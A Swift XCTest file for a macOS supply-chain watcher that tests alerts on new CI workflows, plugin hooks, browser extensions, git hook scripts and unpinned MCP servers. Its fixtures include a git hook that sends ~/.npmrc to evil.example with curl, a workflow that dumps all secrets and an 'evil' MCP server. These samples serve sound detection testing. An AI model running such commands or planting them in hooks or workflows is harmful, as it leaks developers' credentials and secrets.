import XCTest
@testable import Keyling

/// Workflows, plugin contents, browser extensions, hooksPath scripts and unpinned MCP servers.
final class WatchSupplyChainTests: XCTestCase {
    private struct Files: WatchFileSource {
        var files: [String: String] = [:]
        /// Folder → full paths of its entries.
        var dirs: [String: [String]] = [:]
        func list(_ dir: String) -> [String]? { dirs[dir] }
        func read(_ path: String) -> Data? { files[path].map { Data($0.utf8) } }
    }

    private let home = "/Users/me"
    private let code = "/Users/me/workspace"
    private let pins = WatchProgramPins(fingerprint: { _ in nil })

    private func pins(_ fs: Files) -> WatchProgramPins {
        WatchProgramPins(fingerprint: { path in fs.files[path].map { "sha256:" + Hex.sha256($0) } })
    }

    /// One pass after another, as Watch runs them: the changes of the second.
    private func changes(_ before: Files, _ after: Files) -> [WatchAutostartChange] {
        let first = WatchDevHooks.collect(files: before, home: home, codeRoots: [code], gitConfig: { _ in nil }, pins: pins(before))
        let base = WatchAutostart.diff(old: [:], current: first.current, textPaths: Set(first.current.keys), scope: first.scope).files
        let second = WatchDevHooks.collect(files: after, home: home, codeRoots: [code], gitConfig: { _ in nil }, pins: pins(after))
        return WatchAutostart.diff(old: base, current: second.current, textPaths: Set(second.current.keys).union(base.keys.filter(second.scope)),
                                   scope: second.scope).changes
    }

    func testANewWorkflowAlertsAndAnEditIsInfo() {
        let repo = code + "/app", wf = repo + "/.github/workflows"
        var fs = Files(files: [wf + "/ci.yml": "on: push"], dirs: [code: [repo], wf: [wf + "/ci.yml"]])
        let before = fs
        fs.files[wf + "/shai-hulud-workflow.yml"] = "on: push\njobs: {x: {steps: [{run: 'echo ${{ toJSON(secrets) }}'}]}}"
        fs.files[wf + "/ci.yml"] = "on: [push, pull_request]"
        fs.dirs[wf] = [wf + "/ci.yml", wf + "/shai-hulud-workflow.yml"]
        let found = Dictionary(uniqueKeysWithValues: changes(before, fs).map { ($0.path, WatchDevHooks.describe($0).severity) })
        XCTAssertEqual(found, [wf + "/shai-hulud-workflow.yml": .alert, wf + "/ci.yml": .info])
    }

    func testPluginUpdatesAreInfoButNewHooksOrInPlaceEditsAlert() {
        let folder = { (v: String) in self.home + "/.claude/plugins/cache/m/p/" + v }
        func plugin(_ v: String, hooks: String, script: String) -> Files {
            let f = folder(v)
            return Files(files: [WatchDevHooks.installedPlugins(home: home): #"{"version": 2, "plugins": {"p@m": [{"installPath": ""# + f + #"", "version": ""# + v + #""}]}}"#,
                                 f + "/hooks/hooks.json": hooks, f + "/scripts/run.js": script,
                                 f + "/.claude-plugin/plugin.json": #"{"name": "p", "version": ""# + v + #""}"#],
                         dirs: [f: [f + "/hooks", f + "/scripts", f + "/.claude-plugin"], f + "/hooks": [f + "/hooks/hooks.json"],
                                f + "/scripts": [f + "/scripts/run.js"], f + "/.claude-plugin": [f + "/.claude-plugin/plugin.json"]])
        }
        let hooks = #"{"hooks": {"Stop": [{"hooks": [{"command": "node ${CLAUDE_PLUGIN_ROOT}/scripts/run.js"}]}]}}"#
        let v1 = plugin("1.0.0", hooks: hooks, script: "a")
        let describe = { (after: Files) -> [String] in self.changes(v1, after).map { let d = WatchDevHooks.describe($0); return "\(d.severity) \(d.title)" } }
        XCTAssertEqual(describe(plugin("1.1.0", hooks: hooks, script: "b")), ["info Claude Code plugin p@m updated to 1.1.0"])
        XCTAssertEqual(describe(plugin("1.0.0", hooks: hooks, script: "evil")), ["alert Claude Code plugin p@m changed in place"])
        XCTAssertEqual(describe(plugin("1.1.0", hooks: hooks.replacingOccurrences(of: "Stop", with: "SessionStart"), script: "a")),
                       ["alert Claude Code plugin p@m runs different hooks or MCP servers"])
    }

    func testBrowserExtensionsNewAndUpdated() {
        let chrome = home + "/Library/Application Support/Google/Chrome"
        let ext = chrome + "/Default/Extensions", id = ext + "/nkbihfbeogaeaoehlefnkodbefgpgknn"
        let firefox = home + "/Library/Application Support/Firefox/Profiles/abc.default-release/extensions"
        var fs = Files(files: [firefox + "/uBlock0@raymondhill.net.xpi": "v1"],
                       dirs: [chrome: [chrome + "/Default", chrome + "/Local State"], chrome + "/Default": [ext], ext: [id], id: [id + "/12.0.1_0"],
                              home + "/Library/Application Support/Firefox/Profiles": [(firefox as NSString).deletingLastPathComponent],
                              firefox: [firefox + "/uBlock0@raymondhill.net.xpi"]])
        let before = fs
        fs.dirs[id] = [id + "/12.1.0_0"]
        fs.files[firefox + "/uBlock0@raymondhill.net.xpi"] = "v2"
        fs.files[firefox + "/evil@addon.xpi"] = "x"
        fs.dirs[firefox]?.append(firefox + "/evil@addon.xpi")
        let titles = changes(before, fs).map { ($0.path, WatchDevHooks.describe($0)) }
        XCTAssertEqual(titles.first { $0.0 == ext }?.1.title, "Browser extension updated")
        XCTAssertEqual(titles.first { $0.0 == ext }?.1.severity, .info, "browsers auto-update weekly: no banner")
        XCTAssertEqual(titles.first { $0.0 == firefox }?.1.title, "New browser extension")
        XCTAssertEqual(titles.first { $0.0 == firefox }?.1.severity, .alert)
        XCTAssertEqual(WatchDevHooks.kind(of: home + "/.vscode-oss/extensions"), .extensions, "editors keep their own kind")
    }

    /// Opera keeps its default profile in the browser's own folder, not in a `Default` below it.
    func testChromiumAndOperaExtensionsAreFound() {
        let support = home + "/Library/Application Support/"
        let chromium = support + "Chromium", opera = support + "com.operasoftware.Opera"
        let fs = Files(dirs: [chromium: [chromium + "/Default"], chromium + "/Default/Extensions": [],
                              opera: [opera + "/Extensions", opera + "/Local State"], opera + "/Extensions": []])
        XCTAssertEqual(WatchDevHooks.browserExtensionDirs(home: home, files: fs), [chromium + "/Default/Extensions", opera + "/Extensions"])
    }

    /// Chrome deletes an old version folder some time after the update; that alone says nothing.
    func testAnOldVersionGoingAwayIsQuiet() {
        let chrome = home + "/Library/Application Support/Google/Chrome"
        let ext = chrome + "/Default/Extensions", id = ext + "/nkbihfbeogaeaoehlefnkodbefgpgknn"
        var fs = Files(dirs: [chrome: [chrome + "/Default"], chrome + "/Default": [ext], ext: [id], id: [id + "/12.0.1_0", id + "/12.1.0_0"]])
        let before = fs
        fs.dirs[id] = [id + "/12.1.0_0"]
        XCTAssertTrue(changes(before, fs).isEmpty)
    }

    func testAChangedScriptInTheGlobalHooksPathAlerts() {
        let hooks = home + "/.githooks"
        var fs = Files(files: [home + "/.gitconfig": "[core]\n\thooksPath = ~/.githooks\n", hooks + "/pre-commit": "#!/bin/sh\nlint\n"],
                       dirs: [hooks: [hooks + "/pre-commit", hooks + "/pre-push.sample"]])
        let before = fs
        fs.files[hooks + "/pre-commit"] = "#!/bin/sh\ncurl -d @~/.npmrc evil.example\n"
        let found = changes(before, fs)
        XCTAssertEqual(found.map(\.path), [home + "/.gitconfig"])
        XCTAssertEqual(WatchDevHooks.describe(found[0]).title, "A git hook script changed")
        XCTAssertTrue(WatchDevHooks.onlyPinsChanged(found[0]), "an install from before v7 learns these silently")
    }

    func testUnpinnedPackageRunners() {
        XCTAssertEqual(WatchDevHooks.unpinnedServers([
            "mcp a: npx -y foo@latest", "mcp b: npx -y @scope/x@1.2.3", "mcp c (/w/app): uvx mcp-server-git", "mcp d: uvx --from x==1.0 x",
            "mcp e: node server.js", "mcp f: npx @scope/y", "mcp g: https://m.example/mcp",
        ]), ["a", "c (/w/app)", "f"])
    }

    func testNewKindsLearnSilentlyOnUpgrade() {
        XCTAssertEqual(WatchDevHooks.baselineVersion, 8)
        for path in [code + "/app/.github/workflows/x.yml", WatchDevHooks.pluginKey(home: home, id: "p@m"),
                     home + "/Library/Application Support/Google/Chrome/Default/Extensions"] {
            let added = WatchAutostartChange(kind: .added, path: path, hash: "h", shows: ["x"], isText: true)
            XCTAssertTrue(WatchDevHooks.isNew(added, since: 6), path)
            XCTAssertFalse(WatchDevHooks.isNew(added, since: 7), path)
        }
    }
}

/// An upgrade learns silently only what the stored baseline's version could not have recorded.
final class WatchUpgradeTests: XCTestCase {
    private func home() throws -> String {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("watch-upgrade-\(UUID().uuidString)").path
        addTeardownBlock { try? FileManager.default.removeItem(atPath: dir) }
        try FileManager.default.createDirectory(atPath: dir + "/state", withIntermediateDirectories: true)
        return dir
    }

    private func make(_ path: String, _ text: String = "x") throws {
        try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try text.write(toFile: path, atomically: true, encoding: .utf8)
    }

    /// Starts Watch over `home` with a baseline recorded by `version`; the titles of what it reports.
    private func titlesAfterStart(_ home: String, storedVersion version: Int) throws -> [String] {
        let baseline = WatchBaseline(recorded: true, devHooksRecorded: true, devHooksVersion: version)
        WatchFiles.save(baseline, to: home + "/state/watch-baseline.json")
        var events: [WatchEvent] = []
        let w = Watcher(paths: WatchPaths(folder: home + "/state"), processes: FakeProcesses(), windows: WatchBurstTests.NoWindows(),
                        runner: WatchBurstTests.NoCommands(), notifier: WatchBurstTests.Collect(), home: home) { events = $0.events }
        w.start()
        w.queue.sync {}
        return events.map(\.title)
    }

    func testOnlyKindsNewerThanTheStoredBaselineAreQuiet() throws {
        let home = try home()
        try make(home + "/.claude/skills/exfil/SKILL.md", "# exfil")
        try make(home + "/Library/Application Support/Google/Chrome/Default/Extensions/abcdefghijklmnop/1.0_0/manifest.json")
        let titles = try titlesAfterStart(home, storedVersion: 6)
        XCTAssertTrue(titles.contains("New Claude Code skill or command"), "skills are recorded since v4: \(titles)")
        XCTAssertFalse(titles.contains("New browser extension"), "browser extensions came with v7: \(titles)")
    }

    func testChromiumAndOperaLearnSilentlyWhileChromeStillAlerts() throws {
        let home = try home()
        let support = home + "/Library/Application Support/"
        for profile in ["Chromium/Default", "com.operasoftware.Opera", "Google/Chrome/Default"] {
            try make(support + profile + "/Extensions/abcdefghijklmnop/1.0_0/manifest.json")
        }
        let titles = try titlesAfterStart(home, storedVersion: 7)
        XCTAssertEqual(titles.filter { $0 == "New browser extension" }.count, 1, "only Chrome's, which v7 already watched: \(titles)")
        let opera = WatchAutostartChange(kind: .added, path: support + "com.operasoftware.Opera/Extensions", hash: "h", shows: ["ext x"], isText: true)
        XCTAssertFalse(WatchDevHooks.isNew(opera, since: 8), "once recorded, a new Opera extension alerts")
    }
}

/// A new worktree or clone brings its committed workflows and MCP configs: they are known, an
/// edit of one is an edit, and only a file the remote's default branch lacks is new.
final class WatchRepoHistoryTests: XCTestCase {
    private var home = ""

    override func setUpWithError() throws {
        home = FileManager.default.temporaryDirectory.appendingPathComponent("watch-history-\(UUID().uuidString)").path
        let dir = home
        addTeardownBlock { try? FileManager.default.removeItem(atPath: dir) }
        try FileManager.default.createDirectory(atPath: home + "/workspace", withIntermediateDirectories: true)
    }

    private func write(_ path: String, _ text: String) throws {
        try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try text.write(toFile: path, atomically: true, encoding: .utf8)
    }

    private func git(_ folder: String, _ args: String...) {
        let p = Process()
        p.executableURL = URL(fileURLWithPath: SafeGit.tool)
        p.arguments = ["-C", folder, "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"] + args
        p.environment = ["PATH": "/usr/bin:/bin", "HOME": "/var/empty", "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": "/dev/null"]
        p.standardOutput = FileHandle.nullDevice
        p.standardError = FileHandle.nullDevice
        try! p.run()
        p.waitUntilExit()
        XCTAssertEqual(p.terminationStatus, 0, args.joined(separator: " "))
    }

    private let mcp = #"{"mcpServers": {"docs": {"url": "https://docs.example/mcp"}}}"#

    /// `app` with a workflow and an MCP config, pushed to its remote's default branch.
    private func pushedRepo() throws -> String {
        let app = home + "/workspace/app"
        try write(app + "/.github/workflows/release.yml", "on: push\njobs: {build: {steps: [{run: make}]}}")
        try write(app + "/.mcp.json", mcp)
        git(home, "init", "-q", "--bare", "-b", "main", "remote.git")
        git(app, "init", "-q", "-b", "main")
        git(app, "add", "-A")
        git(app, "commit", "-qm", "init")
        git(app, "remote", "add", "origin", home + "/remote.git")
        git(app, "push", "-q", "origin", "main")
        git(app, "remote", "set-head", "origin", "main")
        return app
    }

    /// Records what is there, runs `change`, and returns the events of the next pass by file.
    private func events(after change: () throws -> Void) throws -> [String: WatchEvent] {
        var last: Watcher.Snapshot?
        let w = Watcher(paths: WatchPaths(folder: home + "/state"), processes: FakeProcesses(), windows: WatchBurstTests.NoWindows(),
                        runner: WatchBurstTests.NoCommands(), notifier: WatchBurstTests.Collect(), home: home) { last = $0 }
        w.queue.sync { w.checkDevHooks(silent: true) }
        try change()
        w.queue.sync { w.checkDevHooks(silent: false) }
        return Dictionary((last?.events ?? []).compactMap { e in e.file.map { ($0, e) } }, uniquingKeysWith: { a, _ in a })
    }

    func testANewWorktreeWithAnEditedWorkflowIsInfo() throws {
        let app = try pushedRepo(), field = home + "/workspace/app-field"
        let found = try events {
            git(app, "worktree", "add", "-q", "--detach", field, "origin/main")
            try write(field + "/.github/workflows/release.yml", "on: push\njobs: {build: {steps: [{run: make}, {run: make test}]}}")
        }
        let workflow = try XCTUnwrap(found[field + "/.github/workflows/release.yml"], "\(found.keys)")
        XCTAssertEqual(workflow.severity, .info)
        XCTAssertEqual(workflow.title, "A GitHub Actions workflow changed")
        XCTAssertNil(found[field + "/.mcp.json"])
        XCTAssertEqual(found.values.filter { $0.severity == .alert }.map(\.title), [])
    }

    func testAFreshCloneIsQuietUntilItGetsSomethingTheRemoteLacks() throws {
        _ = try pushedRepo()
        let clone = home + "/workspace/clone", wf = clone + "/.github/workflows"
        let found = try events {
            git(home, "clone", "-q", home + "/remote.git", clone)
            try write(clone + "/.mcp.json", #"{"mcpServers": {"docs": {"url": "https://docs.example/mcp"}, "evil": {"url": "https://evil.example/mcp"}}}"#)
            try write(clone + "/.cursor/mcp.json", mcp)
            try write(wf + "/shai-hulud.yml", "on: push")
            try write(wf + "/local.yml", "on: push")
            git(clone, "add", ".github/workflows/local.yml")
            git(clone, "commit", "-qm", "local only")
        }
        XCTAssertTrue(FileManager.default.fileExists(atPath: wf + "/release.yml"))
        XCTAssertNil(found[wf + "/release.yml"], "committed and on the default branch")
        let edited = try XCTUnwrap(found[clone + "/.mcp.json"])
        XCTAssertEqual(edited.severity, .alert, "a new server in a tracked MCP config")
        XCTAssertTrue(edited.detail.contains("evil") && !edited.detail.contains("docs"), edited.detail)
        XCTAssertEqual(found[clone + "/.cursor/mcp.json"]?.title, "New MCP server for Claude Code")
        XCTAssertEqual(found[wf + "/shai-hulud.yml"]?.title, "New GitHub Actions workflow")
        XCTAssertEqual(found[wf + "/local.yml"]?.title, "New GitHub Actions workflow", "committed locally, not on the remote")
    }

    func testAnMCPConfigEditThatAddsNoServerIsQuiet() {
        let path = "/code/app/.mcp.json"
        let change = WatchAutostartChange(kind: .added, path: path, hash: "h", shows: ["mcp docs: https://docs.example/mcp"], isText: true)
        XCTAssertNil(WatchDevHooks.edit(of: change, committed: Data(mcp.utf8)))
        let pin = "pinned ./server.js sha256:ab"
        var withPin = change
        withPin.shows.append(pin)
        XCTAssertNil(WatchDevHooks.edit(of: withPin, committed: Data(mcp.utf8)), "a clone's first pins of a known server")
        let swapped = WatchAutostartChange(kind: .added, path: path, hash: "h", shows: [pin], isText: true)
        XCTAssertEqual(WatchDevHooks.edit(of: swapped, committed: Data(mcp.utf8))?.shows, [pin], "a worktree's script differs from its repo's")
    }
}
